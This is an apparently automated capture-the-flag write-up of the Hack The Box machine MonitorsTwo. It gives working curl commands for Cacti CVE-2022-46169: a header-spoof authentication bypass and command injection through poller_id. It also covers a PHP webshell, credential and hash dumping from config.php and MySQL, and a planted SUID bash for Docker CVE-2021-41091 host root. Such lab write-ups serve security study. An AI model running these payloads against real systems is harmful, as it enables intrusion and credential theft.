# MonitorsTwo (HTB machine 539)

- **Difficulty** 37 (Easy), Linux
- **Started** 2026-11-26T20:20:23Z, IP `10.129.228.231`
- **ArTeX task** 68
- **User flag** `b1a9b7a659a24f5e7d3f65c1d06971d7` — accepted
- **Root flag** `e73f254c8836c97eb89a8d462d2e0ee0` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 64 blobs referencing `10.129.228.231`.
- ArTeX task `68`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Cacti remote_agent.php unauthenticated auth bypass + command injection (CVE-2022-46169) (finding #132, `command_injection`)
  - **high** — Docker overlay2 0701 permission flaw (CVE-2021-41091) leads to host root via SUID bash in container upperdir (finding #133, `privilege_escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.228.231, port 80/tcp (nginx/1.18.0 (Ubuntu), X-Powered-By: PHP/7.4.33), Cacti web root /var/www/html (file timestamps dated Aug 14 2022, consistent with Cacti 1.2.22; exact version not independently pinned). (finding #132)
- Vulnerable endpoint: GET /remote_agent.php — unauthenticated; auth gate defeated by X-Forwarded-For: 127.0.0.1. (finding #132)
- Vulnerable parameter: poller_id on action=polldata (combined with host_id, local_data_ids[0]). (finding #132)
- Privilege obtained: www-data (uid 33) inside container 50bca5e748b0 / 172.19.0.3. (finding #132)
- Related but separate finding: #882 (SUID capsh → overlay2 upperdir SUID bash → host root) — reported independently, not merged here. (finding #132)
- Host: 10.129.228.231 (monitorstwo), Ubuntu 20.04.6 LTS, kernel 5.4.0-147-generic. (finding #133)
- Package: Docker 20.10.5+dfsg1, build 55c4c88 (vulnerable range, fixed in 20.10.9). (finding #133)
- Paths: /var/lib/docker (drwx--x--x, 0711), /var/lib/docker/overlay2 (drwx-----x, 0701), and every /var/lib/docker/overlay2/<id>/diff upperdir reachable by traversal (e.g. <hex omitted>). (finding #133)
- Containers: all overlay2-backed containers on the host (the Cacti web/DB containers were used here). (finding #133)
- Prerequisite account: local user marcus (uid 1000), password <password omitted> recovered from the Cacti user_auth table hash <hash omitted> (finding #133)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #132 (critical, `command_injection`) — Cacti remote_agent.php unauthenticated auth bypass + command injection (CVE-2022-46169)**
- **Enumeration / affected scope:** (1) Asset: 10.129.228.231, port 80/tcp (nginx/1.18.0 (Ubuntu), X-Powered-By: PHP/7.4.33), Cacti web root /var/www/html (file timestamps dated Aug 14 2022, consistent with Cacti 1.2.22; exact version not independently pinned). (2) Vulnerable endpoint: GET /remote_agent.php — unauthenticated; auth gate defeated by X-Forwarded-For: 127.0.0.1. (3) Vulnerable parameter: poller_id on action=polldata (combined with host_id, local_data_ids[0]). (4) Privilege obtained: www-data (uid 33) inside container 50bca5e748b0 / 172.19.0.3. (5) Related but separate finding: #882 (SUID capsh → overlay2 upperdir SUID bash → host root) — reported independently, not merged here.
- **Attack path:** The Cacti instance exposed on http://10.129.228.231/ is vulnerable to CVE-2022-46169: remote_agent.php accepts requests without authentication whenever the client address check can be spoofed with an X-Forwarded-For: 127.0.0.1 header, and once admitted the poller_id parameter of action=polldata is concatenated into a shell command without escaping, giving unauthenticated remote command execution as www-data inside the Cacti container (50bca5e748b0, 172.19.0.3).
- **Key reproduction steps:** (1) Confirm Cacti is present and remote_agent.php is reachable unauthenticated: curl -s --noproxy '*' -i http://10.129.228.231/remote_agent.php → HTTP/1.1 200 OK, body Unknown Agent Request. (2) Bypass the client_addr check and read poller data (proves authenticated code path without credentials): curl -s --noproxy '*' "http://10.129.228.231/remote_agent.php?action=polldata&local_data_ids%5B0%5D=6&host_id=1&poller_id=1" -H 'X-Forwarded-For: 127.0.0.1' → [{"value":"0","rrd_name":"uptime","local_data_id":"6"}] (3) Inject a shell command through poller_id to write a file into the webroot: curl -s --noproxy '*' "http://10.129.228.231/remote_agent.php?action=polldata&local_data_ids%5B0%5D=6&host_id=1&poller_id=1%3becho%20pwned_poller%20%3e%20%2fvar%2fwww%2fhtml%2fxx.txt%3b" -H 'X-Forwarded-For: 127.0.0.1' then curl -s --noproxy '*' http://10.129.228.231/xx.txt → pwned_poller. (4) Escalate the blind injection to clean interactive command execution by writing a webshell with the same primitive (base64 payload of <?php system($_GET['c']); ?> into /var/www/html/s.php), then: curl -s --noproxy '*' "http://10.129.228.231/s.php?c=id%3Bhostname" → uid=33(www-data) ... / 50bca5e748b0. (5) Read credentials through the webshell: cat /var/www/html/include/config.php → $database_username='root'; $database_password=<redacted>; $database_hostname='db'; (6) Dump users through the webshell: mysql -h db -uroot -proot cacti -e "select id,username,password,enabled from user_auth;" → the hash table shown below; crack/validate marcus.
- **Outcome / measured impact:** 3 of 3 command-injection payload variants executed successfully; 5 of 5 attacker requests returned attacker-controlled content (data read, file write, id/hostname, config.php, SQL dump). Zero requests were blocked or filtered. Arbitrary file write confirmed in the document root: GET /xx.txt returned the injected string pwned_poller. Code execution confirmed: id;hostname returned uid=33(www-data) gid=33(www-data) groups=33(www-data) on host 50bca5e748b0. Credential/data disclosure from the RCE: DB credentials root:root at host db; select id,username,password,enabled from user_auth returned 4 rows (3 real accounts: admin, guest, marcus), with marcus's hash validated by a successful SSH login (password <password omitted>) — i.e. the RCE converted into a durable operating-system account. Not measured / scope limits: only host_id=1 / local_data_id=6 was polled, so the raw number of valid host_id values (each an additional injection entry point) was not enumerated; and no lateral scan from the container was performed (out of scope here). Both are "further reachable, unquantified". Proof basis: executed live against the target during work#8 (intent 878); raw tool output is quoted below. No HTTP traffic was auto-bound to this finding (bindings: [], version 0) — evidence is the recorded command output from the run.

**Finding #133 (high, `privilege_escalation`) — Docker overlay2 0701 permission flaw (CVE-2021-41091) leads to host root via SUID bash in container upperdir**
- **Enumeration / affected scope:** (1) Host: 10.129.228.231 (monitorstwo), Ubuntu 20.04.6 LTS, kernel 5.4.0-147-generic. (2) Package: Docker 20.10.5+dfsg1, build 55c4c88 (vulnerable range, fixed in 20.10.9). (3) Paths: /var/lib/docker (drwx--x--x, 0711), /var/lib/docker/overlay2 (drwx-----x, 0701), and every /var/lib/docker/overlay2/<id>/diff upperdir reachable by traversal (e.g. <hex omitted>). (4) Containers: all overlay2-backed containers on the host (the Cacti web/DB containers were used here). (5) Prerequisite account: local user marcus (uid 1000), password <password omitted> recovered from the Cacti user_auth table hash <hash omitted>
- **Attack path:** /var/lib/docker is 0711 and /var/lib/docker/overlay2 is 0701 on the MonitorsTwo host (Docker 20.10.5+dfsg1), so an unprivileged local user (marcus) can traverse into the diff upperdir of any container layer and execute a root-owned SUID binary stored there. Using the container-root shell obtained through the Cacti RCE (finding #132), a SUID bash was planted in the Cacti container's own upperdir; executing it from the host as marcus yielded euid=0(root) and /root/root.txt. This is the overlay2 permission flaw CVE-2021-41091 (fixed in Docker 20.10.9).
- **Key reproduction steps:** (1) Confirm the vulnerable permission layout and Docker version from the host as marcus: ls -ld /var/lib/docker /var/lib/docker/overlay2; docker --version → drwx--x--x ... /var/lib/docker, drwx-----x ... /var/lib/docker/overlay2, Docker version 20.10.5+dfsg1. (2) Identify the container's writable upperdir from inside the container (via the webshell): grep -m1 overlay /proc/self/mountinfo → upperdir=/var/lib/docker/overlay2/<hex omitted>/diff. (3) As www-data inside the container, use the SUID /sbin/capsh (present in the image, -rwsr-xr-x root root) to become euid 0 inside the container and plant a SUID copy of bash into the container's own upperdir: /sbin/capsh -- -p -c 'id; cp /bin/bash /tmp/bash; chmod 4755 /tmp/bash; ls -l /tmp/bash' → uid=33(www-data) ... euid=0(root) and -rwsr-xr-x 1 root www-data 1234376 /tmp/bash. (4) From the host as marcus, traverse the 0701 overlay2 directory to that same file and execute it with -p (preserve euid): /var/lib/docker/overlay2/<hex omitted>/diff/tmp/bash -p -c 'id; cat /root/root.txt' → uid=1000(marcus) gid=1000(marcus) euid=0(root) groups=1000(marcus) followed by the root flag. Result: host root, root.txt read in one attempt.
- **Outcome / measured impact:** 1 of 1 host executions of the planted SUID binary returned uid=1000(marcus) euid=0(root) and printed the 32-hex-char root flag <hex omitted> (file /root/root.txt, directory mode 0700, unreadable before escalation). 1 of 1 SUID-plant attempt inside the container (/sbin/capsh -- -p -c ...) returned euid=0(root) and left -rwsr-xr-x 1 root www-data /tmp/bash. 3 of 3 direct host executions of the *lower-layer* pre-existing /sbin/capsh failed (undefined symbol: cap_iab_get_proc — host libcap 2.32 vs. container libcap), showing the library mismatch is a real blocker and that the working path was the deliberately planted static SUID bash, not the image's capsh. 1 of 1 mount --bind /root attempt as host marcus was refused (mount: only root can use "--bind" option), confirming no other trivial host SUID route was left open. Proof basis: executed live against 10.129.228.231 (SSH as marcus via paramiko + HTTP webshell inside the Cacti container), not static analysis.

### Privilege escalation

- **Finding #133 (high) — Docker overlay2 0701 permission flaw (CVE-2021-41091) leads to host root via SUID bash in container upperdir:** /var/lib/docker is 0711 and /var/lib/docker/overlay2 is 0701 on the MonitorsTwo host (Docker 20.10.5+dfsg1), so an unprivileged local user (marcus) can traverse into the diff upperdir of any container layer and execute a root-owned SUID binary stored there. Using the container-root shell obtained through the Cacti RCE (finding #132), a SUID bash was planted in the Cacti container's own upperdir; executing it from the host as marcus yielded euid=0(root) and /root/root.txt. This is the overlay2 permission flaw CVE-2021-41091 (fixed in Docker 20.10.9).

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 539).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=68` has status `done`, completed `2026-11-26T20:27:11.924507+00:00`.
- Findings recorded for this task: 2 (finding IDs #132, #133).

### Source references

- Queue entry: `notes/queue.json` (id 539, slug `monitorstwo-539`, state `solved`, retired `true`).
- Task record: `data/tasks/68/` (1 files; task name `HTB MonitorsTwo (10.129.228.231)`).
- Local ARTEX task DB findings: #132, #133.
- Captured transcripts: `data/transcripts/conv-133.jsonl`, `data/transcripts/conv-134.jsonl`, `data/transcripts/exp68-planner.jsonl`, `data/transcripts/exp68-worker-i878.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 64 blobs referencing `10.129.228.231`.
- Historical ARTEX run log: `.work/logs/box-539.log` (main checkout).
